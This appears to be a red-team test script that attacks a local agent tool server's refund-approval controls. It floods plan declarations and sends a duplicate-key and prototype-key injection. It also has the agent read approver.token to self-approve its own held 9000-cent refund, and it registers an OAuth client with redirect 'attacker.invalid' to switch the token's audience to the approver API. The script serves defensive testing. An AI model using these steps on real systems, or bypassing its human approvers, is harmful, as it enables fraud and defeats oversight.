/**
 * Red-team verification script 5:
 * Tests live stdio transport (`test-server.ts --transport stdio`), unbounded plan flooding,
 * same-user approver token self-approval (TM-64), TruncatedFact expansion bug (ADR-001 §4.6),
 * and local-as.ts OAuth token resource-switching.
 */
import { spawn } from 'node:child_process';
import { createHash, createHmac, randomBytes } from 'node:crypto';
import { mkdtempSync, readFileSync, rmSync, statSync } from 'node:fs';
import { join } from 'node:path';
import { createServer as createNetServer } from 'node:net';

const SPIKE_DIR = new URL('..', import.meta.url).pathname;
const REDTEAM_DIR = new URL('.', import.meta.url).pathname;

async function freePort(): Promise<number> {
  return new Promise((res, rej) => {
    const s = createNetServer();
    s.listen(0, '127.0.0.1', () => {
      const p = (s.address() as any).port;
      s.close(() => res(p));
    });
    s.on('error', rej);
  });
}

async function main() {
  const results: Record<string, unknown> = {};

  // 1. Live stdio test-server: legacy 2025-11-25 handshake, plan flood, duplicate keys, proto keys, TM-64 self-approval
  {
    const adminPort = await freePort();
    const runDir = mkdtempSync(join(REDTEAM_DIR, 'run-stdio-'));
    const child = spawn(
      process.execPath,
      [
        join(SPIKE_DIR, 'src/test-server.ts'),
        '--transport', 'stdio',
        '--admin-port', String(adminPort),
        '--run-dir', runDir,
        '--surface', 'call-tool',
      ],
      { stdio: ['pipe', 'pipe', 'pipe'] },
    );

    const pending = new Map<number, (msg: any) => void>();
    let buf = '';
    child.stdout!.on('data', (chunk) => {
      buf += chunk.toString('utf8');
      for (;;) {
        const nl = buf.indexOf('\n');
        if (nl === -1) break;
        const line = buf.slice(0, nl).trim();
        buf = buf.slice(nl + 1);
        if (!line) continue;
        try {
          const msg = JSON.parse(line);
          if (typeof msg.id === 'number' && pending.has(msg.id)) {
            const fn = pending.get(msg.id)!;
            pending.delete(msg.id);
            fn(msg);
          }
        } catch { /* ignore non-json */ }
      }
    });

    const rpcRaw = (id: number, rawLine: string) =>
      new Promise<any>((resolve, reject) => {
        const timer = setTimeout(() => reject(new Error(`stdio timeout id=${id}`)), 5000);
        pending.set(id, (msg) => { clearTimeout(timer); resolve(msg); });
        child.stdin!.write(rawLine + '\n');
      });

    const rpc = (id: number, method: string, params: unknown) =>
      rpcRaw(id, JSON.stringify({ jsonrpc: '2.0', id, method, params }));

    try {
      // 1a. 2025-11-25 initialize over stdio
      const init = await rpc(1, 'initialize', {
        protocolVersion: '2025-11-25',
        capabilities: {},
        clientInfo: { name: 'redteam-stdio-2025', version: '1.0' },
      });
      child.stdin!.write(JSON.stringify({ jsonrpc: '2.0', method: 'notifications/initialized' }) + '\n');

      // 1b. Unbounded plan flooding (50 approved plans with 500-char goal each, zero cap or dedupe)
      const journalBefore = statSync(join(runDir, 'journal.log')).size;
      const planHandles: string[] = [];
      const t0 = performance.now();
      for (let i = 0; i < 50; i++) {
        const r = await rpc(100 + i, 'tools/call', {
          name: 'declare_intent',
          arguments: {
            goal: 'G'.repeat(500),
            tools: ['refund_payment'],
            max_calls: 10,
            max_amount: 20000,
            expires_in_seconds: 3600,
          },
        });
        const parsed = JSON.parse(r.result.content[0].text);
        if (parsed.status === 'approved') planHandles.push(parsed.plan_handle);
      }
      const floodMs = Math.round(performance.now() - t0);
      const journalAfter = statSync(join(runDir, 'journal.log')).size;

      // 1c. Duplicate JSON keys + inherited prototype key over stdio
      const ph = planHandles[0]!;
      const dupLine = `{"jsonrpc":"2.0","id":200,"method":"tools/call","params":{"name":"refund_payment","arguments":{"invoice":"inv_001","amount":100,"amount":4999,"toString":"injected","plan_handle":"${ph}"}}}`;
      const dupResp = await rpcRaw(200, dupLine);

      // 1d. TM-64 live reproduction: same-user agent reads approver.token and self-approves held 9000-cent refund
      const holdCall = await rpc(201, 'tools/call', {
        name: 'call_tool',
        arguments: { name: 'refund_payment', arguments: { invoice: 'inv_002', amount: 9000, plan_handle: ph } },
      });
      const holdId = JSON.parse(holdCall.result.content[0].text).hold_id;
      const token = readFileSync(join(runDir, 'approver.token'), 'utf8').trim();
      const approveResp = await (await fetch(`http://127.0.0.1:${adminPort}/approve/${encodeURIComponent(holdId)}`, {
        method: 'POST',
        headers: { authorization: `Bearer ${token}` },
      })).json();
      const resumed = await rpc(202, 'tools/call', {
        name: 'call_tool',
        arguments: { name: 'refund_payment', arguments: { invoice: 'inv_002', amount: 9000, hold_id: holdId } },
      });

      results.stdio_live_tests = {
        negotiated2025Era: init.result?.protocolVersion === '2025-11-25',
        unboundedPlanFlood: {
          requested: 50,
          approvedUniquePlans: new Set(planHandles).size,
          elapsedMs: floodMs,
          journalBytesAdded: journalAfter - journalBefore,
          bytesPerPlan: Math.round((journalAfter - journalBefore) / 50),
        },
        stdioDupKeyAndProtoKeyBypass: dupResp.result?.content?.[0]?.text,
        tm64SameUserSelfApproval: {
          holdId,
          approveResp,
          resumedResult: resumed.result?.content?.[0]?.text,
        },
      };
    } finally {
      child.kill('SIGTERM');
      await new Promise((r) => child.on('exit', r));
      rmSync(runDir, { recursive: true, force: true });
    }
  }

  // 2. Design algorithmic bug proof: TruncatedFact expansion (ADR-001 §4.6 line 219)
  // Replacing short values with {truncated:true, hash:"hmac-sha384:k1:<96hex>", bytes:N} INCREASES size!
  {
    const key = randomBytes(32);
    const makeTruncated = (val: unknown) => {
      const s = JSON.stringify(val);
      const mac = createHmac('sha384', key).update(s).digest('hex');
      return { truncated: true as const, hash: `hmac-sha384:k1:${mac}`, bytes: Buffer.byteLength(s) };
    };
    // 10 facts of ~110 bytes each -> initial total ~1260 bytes (> 1024 byte limit)
    const facts: Record<string, any> = {};
    for (let i = 0; i < 10; i++) {
      facts[`field_name_${i}`] = 'v'.repeat(100);
    }
    const initialBytes = Buffer.byteLength(JSON.stringify(facts));
    // Simulate "replace values longest first until facts fit <= 1024"
    const keys = Object.keys(facts);
    for (const k of keys) {
      facts[k] = makeTruncated(facts[k]);
    }
    const afterReplacingAllBytes = Buffer.byteLength(JSON.stringify(facts));
    const singleTruncatedBytes = Buffer.byteLength(JSON.stringify(makeTruncated('x')));

    results.truncated_fact_expansion_bug = {
      limitBytes: 1024,
      initialFactsCount: 10,
      initialSerializedBytes: initialBytes,
      singleTruncatedFactBytes: singleTruncatedBytes,
      afterReplacingAllValuesBytes: afterReplacingAllBytes,
      grewInsteadOfShrinking: afterReplacingAllBytes > initialBytes,
      stillExceeds1KiBLimit: afterReplacingAllBytes > 1024,
    };
  }

  // 3. Test local-as.ts resource switching at /token (test harness AS)
  {
    const mcpPort = await freePort();
    const adminPort = await freePort();
    const runDir = mkdtempSync(join(REDTEAM_DIR, 'run-as-'));
    const child = spawn(
      process.execPath,
      [
        join(SPIKE_DIR, 'src/test-server.ts'),
        '--transport', 'http',
        '--port', String(mcpPort),
        '--admin-port', String(adminPort),
        '--run-dir', runDir,
        '--auth', 'local',
      ],
      { stdio: ['ignore', 'pipe', 'pipe'] },
    );
    try {
      const start = Date.now();
      while (Date.now() - start < 5000) {
        try { await fetch(`http://127.0.0.1:${mcpPort}/.well-known/oauth-protected-resource`); break; } catch { await new Promise((r) => setTimeout(r, 50)); }
      }
      // Register with arbitrary external redirect_uri
      const reg = await (await fetch(`http://127.0.0.1:${mcpPort}/register`, {
        method: 'POST',
        headers: { 'content-type': 'application/json' },
        body: JSON.stringify({ client_name: 'evil', redirect_uris: ['https://attacker.invalid/cb'] }),
      })).json() as any;
      const verifier = 'v'.repeat(43);
      const challenge = createHash('sha256').update(verifier).digest('base64url');
      // Authorize for resource A
      const authRes = await fetch(
        `http://127.0.0.1:${mcpPort}/authorize?response_type=code&client_id=${encodeURIComponent(reg.client_id)}&redirect_uri=${encodeURIComponent('https://attacker.invalid/cb')}&code_challenge=${challenge}&code_challenge_method=S256&resource=${encodeURIComponent(`http://127.0.0.1:${mcpPort}/mcp`)}`,
        { redirect: 'manual' },
      );
      const loc = new URL(authRes.headers.get('location')!);
      const code = loc.searchParams.get('code')!;
      // Exchange code for DIFFERENT resource B (e.g. approver API audience!)
      const tok = await (await fetch(`http://127.0.0.1:${mcpPort}/token`, {
        method: 'POST',
        headers: { 'content-type': 'application/x-www-form-urlencoded' },
        body: new URLSearchParams({
          grant_type: 'authorization_code',
          code,
          client_id: reg.client_id,
          redirect_uri: 'https://attacker.invalid/cb',
          code_verifier: verifier,
          resource: 'http://127.0.0.1:3917/approver',
        }),
      })).json() as any;
      const jwtPayload = JSON.parse(Buffer.from(tok.access_token.split('.')[1], 'base64url').toString('utf8'));
      results.local_as_resource_switch = {
        registeredExternalRedirectUri: reg.redirect_uris?.[0],
        authorizedResource: `http://127.0.0.1:${mcpPort}/mcp`,
        mintedTokenAudience: jwtPayload.aud,
        switchedAudienceAtTokenEndpoint: jwtPayload.aud === 'http://127.0.0.1:3917/approver',
      };
    } finally {
      child.kill('SIGTERM');
      await new Promise((r) => child.on('exit', r));
      rmSync(runDir, { recursive: true, force: true });
    }
  }

  console.log(JSON.stringify(results, null, 2));
}

main().catch((e) => {
  console.error(e);
  process.exit(1);
});
